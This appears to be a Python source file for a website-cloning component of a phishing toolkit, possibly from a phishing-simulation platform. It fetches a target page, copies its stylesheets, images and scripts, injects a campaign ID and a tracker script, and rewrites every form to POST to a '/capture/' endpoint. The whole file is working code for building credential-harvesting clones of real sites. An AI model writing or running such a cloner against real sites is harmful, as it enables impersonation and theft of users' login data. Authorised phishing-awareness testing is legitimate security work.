import requests
from requests_html import AsyncHTMLSession
from bs4 import BeautifulSoup
from pathlib import Path
from urllib.parse import urljoin, urlparse
import os
import re

class SiteCloner:
    def __init__(self, output_dir: str = "campaigns/cloned"):
        self.output_dir = Path(output_dir)

    async def clone(self, url: str, campaign_id: str) -> dict:
        campaign_path = self.output_dir / campaign_id
        campaign_path.mkdir(parents=True, exist_ok=True)

        assets_path = campaign_path / "assets"
        assets_path.mkdir(exist_ok=True)

        headers = {"User-Agent": "Mozilla/5.0"}

        session = AsyncHTMLSession()
        r = await session.get(url)
        await r.html.arender(sleep=2)
        html = r.html.html
        await session.close()

        soup = BeautifulSoup(html, "html.parser")

        for tag in soup.find_all("link", rel="stylesheet"):
            href = tag.get("href")
            if href:
                asset_url = urljoin(url, href)
                local = self._download_asset(asset_url, assets_path, headers)
                if local:
                    tag["href"] = f"assets/{local}"


        for tag in soup.find_all("img"):
            src = tag.get("src")
            if src:
                asset_url = urljoin(url, src)
                local = self._download_asset(asset_url, assets_path, headers)
                if local:
                    tag["src"] = f"assets/{local}"

        for tag in soup.find_all("script", src=True):
            src = tag.get("src")
            if src:
                asset_url = urljoin(url, src)
                local = self._download_asset(asset_url, assets_path, headers)
                if local:
                    tag["src"] = f"assets/{local}"

        id_script = soup.new_tag("script")
        id_script.string = f"window.CAMPAIGN_ID = '{campaign_id}';"
        if soup.body:
            soup.body.append(id_script)

        tracker = soup.new_tag("script", src="/static/tracker.js")
        if soup.body:
            soup.body.append(tracker)

        for form in soup.find_all("form"):
            form["action"] = f"/capture/{campaign_id}"
            form["method"] = "POST"

        html_path = campaign_path / "index.html"
        html_path.write_text(str(soup))

        return {
            "campaign_id": campaign_id,
            "cloned_from": url,
            "path": str(html_path),
            "forms_detected": len(soup.find_all("form"))
        }

    def _download_asset(self, url: str, dest: Path, headers: dict) -> str:
        try:
            filename = Path(urlparse(url).path).name
            if not filename or len(filename) > 100:
                return None
            filepath = dest / filename
            if not filepath.exists():
                r = requests.get(url, headers=headers, timeout=5)
                filepath.write_bytes(r.content)
            return filename
        except Exception:
            return None
